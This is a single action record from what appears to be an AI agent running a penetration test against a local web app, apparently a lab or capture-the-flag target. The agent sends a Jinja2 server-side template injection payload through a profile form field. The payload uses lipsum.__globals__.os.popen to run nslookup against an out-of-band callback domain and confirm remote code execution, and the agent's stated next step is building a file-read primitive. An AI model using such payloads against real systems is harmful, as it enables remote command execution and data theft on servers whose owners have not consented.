# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 改用nslookup OOB验证RCE是否真正执行，区分语法错误与命令拦截

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若DNS服务器收到请求则RCE成功，否则500仅为模板解析异常","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if lipsum.__globals__.os.popen('nslookup rce-test.oob.example.com').read() %}{{7*7}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"改用nslookup OOB验证RCE是否真正执行，区分语法错误与命令拦截","identifier":"test_nslookup_oob_rce","next_movements":[{"id":"rebuild_safe_read_primitive","op":"doing"}]}
```

